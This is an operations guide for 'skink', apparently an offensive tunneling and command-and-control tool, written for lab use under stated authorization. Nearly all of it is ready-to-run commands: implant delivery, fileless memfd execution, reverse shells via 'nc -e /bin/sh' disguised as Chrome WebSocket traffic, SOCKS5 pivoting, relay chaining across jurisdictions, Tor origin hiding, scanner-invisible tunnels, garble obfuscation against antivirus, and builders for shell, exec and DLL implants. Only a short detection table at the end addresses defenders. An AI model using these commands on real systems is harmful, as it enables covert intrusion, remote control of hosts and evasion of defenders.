# Skink Operations Guide — Security Research Lab

Operational patterns for using skink in authorized security research environments.
All scenarios assume a controlled lab with written authorization.

## Table of Contents

- [Lab Topology](#lab-topology)
- [1. Encrypted Payload Delivery](#1-encrypted-payload-delivery)
- [2. In-Memory Execution (`--memexec`)](#2-in-memory-execution---memexec)
- [3. Reverse Shell via WSS Tunnel](#3-reverse-shell-via-wss-tunnel)
- [4. SOCKS5 Pivoting](#4-socks5-pivoting)
- [5. Multi-Hop Relay Chaining](#5-multi-hop-relay-chaining)
- [6. Tor / Onion Routing](#6-tor--onion-routing)
- [7. Private Tunnels (Scanner-Invisible)](#7-private-tunnels-scanner-invisible)
- [8. garble Obfuscated Builds](#8-garble-obfuscated-builds)
- [9. Payload Generation (`skink payload`)](#9-payload-generation-skink-payload)
- [Detection Surfaces](#detection-surfaces)
- [Quick Reference: Stealth Configuration](#quick-reference-stealth-configuration)

---

## Lab Topology

```
┌──────────────┐     WSS/QUIC/NOISE     ┌──────────────┐    ACCESS|token    ┌──────────────┐
│  Operator     │◄─────────────────────►│   Relay (VPS) │◄─────────────────►│  Target (VM) │
│  Machine      │   Chrome JA3 cloaked   │  72.x.x.x     │   Noise + TLS      │  Lab host     │
└──────────────┘                        └──────────────┘                    └──────────────┘
```

- **Relay**: VPS with `skink relay --port 9009 --tunnel-tls-cert cert.pem --tunnel-tls-key key.pem`
- **Operator**: Your attack box with skink CLI
- **Target**: Lab VM with skink binary (garble-obfuscated or static)

---

## 1. Encrypted Payload Delivery

Deliver a binary payload through skink's encrypted file transfer (PAKE + NaCl secretbox/AES-GCM).

### Send payload to target

```bash
# Operator side: send the payload
skink send implant.bin --relay 72.167.221.234:9009 --code "secure-code-here"

# Target side: receive the payload
skink receive --relay 72.167.221.234:9009 --code "secure-code-here" --yes
```

### Deliver through Tor (origin obfuscation)

```bash
skink --socks5 127.0.0.1:9050 send --relay target.onion:9009 \
  --code "code" implant.bin
```

### Memory-constrained targets

Set Go's soft memory limit to prevent OOM on low-RAM targets or containers:

```bash
skink --memlimit 64 receive --relay relay:9009 --code "code" --memexec --yes
```

The payload is encrypted with XChaCha20-Poly1305 before transmission.
On the wire it's opaque ciphertext inside a TCP or WSS channel.

---

## 2. In-Memory Execution (`--memexec`)

After receiving a binary, execute it from memory without leaving a disk artifact.

### Linux (memfd_create + fexecve — true disk-less)

```bash
# On target: receive and execute from memory
skink receive --relay 72.167.221.234:9009 --code "code" --memexec --yes
```

The received binary is:
1. Written to disk by the transfer protocol
2. Read into a `memfd_create` anonymous file descriptor
3. Deleted from disk immediately
4. Executed via `fexecve` — the process appears as `/memfd:skink` in `/proc`

### Non-Linux fallback

On macOS/Windows, `--memexec` writes to a temp file, executes it, and deletes
the file after the process exits. Not true disk-less execution.

### Build for memexec

```bash
# Standard build includes memexec support
make build

# For stealth: garble-obfuscated build
make garble
```

---

## 3. Reverse Shell via WSS Tunnel

Expose a local reverse-shell listener through the relay, cloaked as Chrome WebSocket traffic.

### On target (reverse tunnel)

```bash
# Start a reverse shell listener locally
nc -lnvp 4444 &

# Tunnel it through WSS to the relay (appears as Chrome WSS traffic)
skink tunnel --server relay.lab:9090 --transport wss \
  --local 127.0.0.1:4444 \
  --type tcp \
  --pass YOUR_PASSWORD \
  --heartbeat-interval 30 \
  --heartbeat-jitter 0.4 \
  --dummy-traffic 30s
```

`--dummy-traffic` injects periodic heartbeat padding during idle periods to
break silence patterns that ML-based traffic classifiers detect.

### On operator (access the shell)

```bash
# The relay allocates a public port — connect to it
nc relay.lab <allocated-port>
```

### With Noise encryption (double-layer: Noise inside TLS)

Noise static keys can be generated with `skink noise-keygen`, but **Noise key
consumption via a CLI flag is not yet implemented** — only key generation
exists today. Until wired, rely on `--tls` for transport encryption.

```bash
# Generate Noise keypair (server-side config only; client flag not yet wired)
skink noise-keygen
# Output: Public: abc123... Private: def456...

# Target connects over WSS (TLS transport)
skink tunnel --server relay.lab:9090 --transport wss \
  --local 127.0.0.1:4444 \
  --pass YOUR_PASSWORD
```

When Noise client auth lands in a future release, TLS inspection (MITM proxy)
will decrypt TLS but see only Noise-encrypted blobs. Today, use `--tls`.

### Using a self-contained payload binary instead

Instead of running `skink tunnel` interactively on the target, generate a
standalone binary with baked-in config (see [Section 9](#9-payload-generation-skink-payload)):

```bash
# Build a reverse-shell payload on your machine
skink payload shell --relay relay.lab:9090 --pass YOUR_PASSWORD \
  --dummy-traffic 30s --outfile ./payload.elf

# Deploy to target — executes `nc -e /bin/sh` + registers tunnel
./payload.elf
```

---

## 4. SOCKS5 Pivoting

Pivot through the relay's network using SOCKS5 — no root/TUN needed.

### On target (expose relay network as SOCKS5)

```bash
skink tunnel --server relay.lab:9090 --transport wss \
  --type socks5 \
  --socks5-port 1080 \
  --pass YOUR_PASSWORD \
  --dns remote \
  --route 10.0.0.0/8 \
  --bypass 192.168.0.0/16 \
  --dummy-traffic 30s
```

- `--dns remote`: DNS resolves on the relay side (prevents DNS leaks)
- `--route 10.0.0.0/8`: Only tunnel internal traffic
- `--bypass 192.168.0.0/16`: Connect directly to local subnet
- `--dummy-traffic`: Inject periodic heartbeat padding to mask idle patterns

### On operator (pivot through SOCKS5)

```bash
# Configure proxychains
echo "socks5 127.0.0.1 1080" >> /etc/proxychains.conf

# Pivot tools through the tunnel
proxychains nmap -sT -p 445 10.0.0.0/24
proxychains curl http://internal-service:8080
proxychains smbclient //10.0.0.5/share
```

Or directly:
```bash
curl --socks5 127.0.0.1:1080 http://internal-service:8080
```

### Using a self-contained SOCKS5 payload

Instead of running `skink tunnel --type socks5` interactively on the target,
generate a standalone SOCKS5 payload binary:

```bash
skink payload socks --relay relay.lab:9090 --pass YOUR_PASSWORD \
  --os windows --arch amd64 --outfile pivot.exe

# Deploy to Windows target — connects back and registers SOCKS5 tunnel
# automatically. No local listener needed on the target — the relay
# exposes the SOCKS5 endpoint publicly.
```

---

## 5. Multi-Hop Relay Chaining

Chain relays across jurisdictions so each hop only sees its immediate neighbor.

### Setup

```bash
# Relay 1 (public-facing, e.g. CloudFront-fronted)
skink --pass YOUR_PASSWORD relay --port 9009 --upstream relay2.internal:9010

# Relay 2 (mid-hop, different jurisdiction)
skink --pass YOUR_PASSWORD relay --port 9010 --upstream relay3.internal:9011

# Relay 3 (closest to operator)
skink --pass YOUR_PASSWORD relay --port 9011
```

### Target connects to Relay 1

```bash
skink tunnel --server relay1.public:9090 --transport wss --local 127.0.0.1:4444 --pass YOUR_PASSWORD
```

Data flows: Target → Relay 1 → Relay 2 → Relay 3 → Operator.
Each relay only knows its immediate neighbor's IP.

---

## 6. Tor / Onion Routing

Route skink traffic through Tor for origin obfuscation.

### File transfer through Tor

```bash
# Sender routes through Tor SOCKS5
skink --socks5 127.0.0.1:9050 send --relay target.onion:9009 \
  --code "code" payload.bin
```

### Tunnel through Tor

```bash
# Client connects to a .onion relay
skink --socks5 127.0.0.1:9050 tunnel --server skink-relay.onion:9090 --transport tcp \
  --local 127.0.0.1:4444 \
  --pass YOUR_PASSWORD
```

`.onion` addresses resolve via Tor's remote DNS automatically.
Local addresses bypass the proxy.

> **Note**: QUIC transport cannot traverse a TCP SOCKS5 proxy. Use `--transport tcp|wss` when routing through Tor.

### Memory limit on constrained Tor nodes

```bash
skink --memlimit 128 --socks5 127.0.0.1:9050 tunnel \
  --server skink-relay.onion:9090 --transport tcp \
  --local 127.0.0.1:4444 \
  --pass YOUR_PASSWORD
```

---

## 7. Private Tunnels (Scanner-Invisible)

Register tunnels with no public port — accessible only via access token.

### On target (register private tunnel)

```bash
skink tunnel --server relay.lab:9090 --transport wss \
  --local 127.0.0.1:4444 \
  --private \
  --pass YOUR_PASSWORD
```

The relay allocates NO public port. The tunnel is invisible to port scanners.

### On operator (access via token)

```bash
# The relay provides an access token after registration.
# Connect to the private tunnel with the tunnel --access flag:
skink tunnel --server relay.lab:9090 --access <token> --local localhost:4444 --pass YOUR_PASSWORD

# Or run a command through the relay's exec subsystem:
skink exec --server relay.lab:9090 --pass YOUR_PASSWORD -- "whoami"
```

---

## 8. garble Obfuscated Builds

Build skink with symbol obfuscation to reduce signature-based detection.

### Prerequisites

```bash
go install mvdan.cc/garble@latest
```

### Build commands

```bash
# Full obfuscated build
make garble

# Tunnel-only obfuscated build (smaller)
make garble-tunnel

# Cross-compile garble-obfuscated release for all platforms
make garble-release
```

### Per-payload garble obfuscation

Payload binaries generated with `skink payload` can be individually
obfuscated without rebuilding the whole skink binary:

```bash
skink payload shell --relay relay:9090 --pass SECRET --garble --outfile payload.elf

# The --garble flag applies -literals -tiny -seed=random to the payload build.
# Requires 'go install mvdan.cc/garble@latest' on the build machine.
```

This is lighter than full `make garble` — only the smaller payload binary
is obfuscated, not the full skink toolchain.

### What garble does

- Scrambles all Go symbol names (function, type, variable names)
- Obfuscates string literals (`-literals`)
- Strips Go build ID and `.gopclntab` section (`-tiny`)
- Removes `runtime.` prefixes from symbol table

### What garble does NOT do

- Does not change the binary's behavior
- Does not add AV evasion (use `--memexec` for disk-less execution)
- Does not prevent memory scanning by EDR

---

## 9. Payload Generation (`skink payload`)

Generate standalone deployable tunnel payload binaries with baked-in relay
configuration. No config files, env vars, or runtime arguments needed —
everything is compiled into the binary at build time.

### Payload types

| Type | Command | Behaviour |
|------|---------|-----------|
| **Reverse shell** | `skink payload shell` | Starts `nc -e /bin/sh` locally + registers TCP tunnel |
| **Command exec** | `skink payload exec` | Reads commands from tunnel, runs via `/bin/sh -c`, returns output |
| **SOCKS5 proxy** | `skink payload socks` | Registers SOCKS5 tunnel on relay — no local listener needed |
| **Windows DLL** | `skink payload dll` | c-shared DLL exporting `StartTunnel()` |

### Common options (all types)

```bash
--relay value              tunnel relay server address (default: "127.0.0.1:9090")
--pass value               relay password (default: "pass123")
--subdomain value          requested subdomain (random if empty)
--password value           tunnel Basic Auth password
--transport value          transport protocol: tcp, wss, quic (default: "tcp")
--heartbeat value          heartbeat interval in seconds (default: 30)
--jitter value             heartbeat jitter fraction, 0.0-1.0 (default: 0.4)
--dummy-traffic value      dummy heartbeat interval, e.g. 30s
--outfile value, -o value  output path (default: auto-named)
--os value                 target OS: linux, windows, darwin (default: "linux")
--arch value               target arch: amd64, arm64, 386, arm (default: "amd64")
--garble                   obfuscate with garble -literals -tiny -seed=random
--socks5-port value        local SOCKS5 listener port (socks only, default: 1080)
```

### Examples

```bash
# Basic reverse shell payload
skink payload shell --relay relay.lab:9090 --pass SECRET --outfile ./payload

# Cross-compiled Windows command exec with garble
skink payload exec --relay relay.lab:9090 --pass SECRET \
  --os windows --arch amd64 --garble --outfile agent.exe

# SOCKS5 pivot payload for ARM Linux (e.g. Raspberry Pi)
skink payload socks --relay relay.lab:9090 --pass SECRET \
  --os linux --arch arm64 --outfile pivot.elf \
  --dummy-traffic 30s --subdomain mypivot

# Windows DLL for lateral movement
skink payload dll --relay relay.lab:9090 --pass SECRET \
  --transport wss --outfile implant.dll
```

### Deploy & connect

On the **operator** side, after deploying the payload to the target:

```bash
# Reverse shell: the relay allocates a public TCP port
nc relay.lab <allocated-port>

# SOCKS5 pivot: use the relay's public SOCKS5 port
proxychains curl http://internal-target/

# Command exec: send a command through the tunnel
echo "whoami" | nc relay.lab <allocated-port>
```

### How it works

Each `skink payload <type>` command:
1. Reads the template source from `cmd/payload-<type>/`
2. Injects relay config via Go ldflags (`-X main.relay=...`)
3. Compiles with `CGO_ENABLED=0` (except DLL which needs cgo + mingw-w64)
4. Optionally runs garble on the output binary

The resulting binary is statically linked and self-contained — deploy it
via wget, curl, SMB, USB, or skink file transfer.

---

## Detection Surfaces

For blue-team validation in the lab:

| Vector | Detail | Mitigation |
|---|---|---|
| **Persistent WSS** | Long-lived WebSocket to non-mainstream domain | Host behind CloudFront/Cloudflare |
| **JA4 fingerprint** | utls Chrome fingerprint may drift from real Chrome | Keep utls version current |
| **Heartbeat pattern** | Configurable interval + jitter reduces regularity | `--heartbeat-jitter 0.5+` |
| **Dummy traffic** | Periodic padding breaks silence detection | `--dummy-traffic <interval>` randomizes padding size |
| **yamux frames** | Visible inside decrypted WebSocket if Noise disabled | Always use `--tls` for transport encryption |
| **QUIC connection IDs** | May be fingerprintable by DPI | Use WSS as primary transport |
| **Binary strings** | `"Skink"` magic bytes, error messages | `make garble` + `-ldflags "-s -w"`; or `skink payload --garble` |
| **Payload binary artifact** | Standalone payload left on target filesystem | Use `--memexec` receive or clear after use |
| **memfd process** | `/proc/<pid>/exe` shows `/memfd:skink` | Acceptable for most lab scenarios |
| **UPX packer** | **AV staple** — never UPX-compress implants | Use `make garble` or `skink payload --garble` instead of UPX |

---

## Quick Reference: Stealth Configuration

```bash
# Maximum stealth tunnel configuration
skink --socks5 127.0.0.1:9050 tunnel --server relay.lab:9090 --transport wss \
  --local 127.0.0.1:4444 \
  --type tcp \
  --private \
  --pass YOUR_PASSWORD \
  --heartbeat-interval 45 \
  --heartbeat-jitter 0.5 \
  --dns remote \
  --dummy-traffic 30s
```

```bash
# Stealth payload delivery + in-memory execution
skink --socks5 127.0.0.1:9050 receive \
  --relay relay.lab:9009 \
  --code "one-time-code" \
  --memexec \
  --memlimit 64 \
  --yes
```
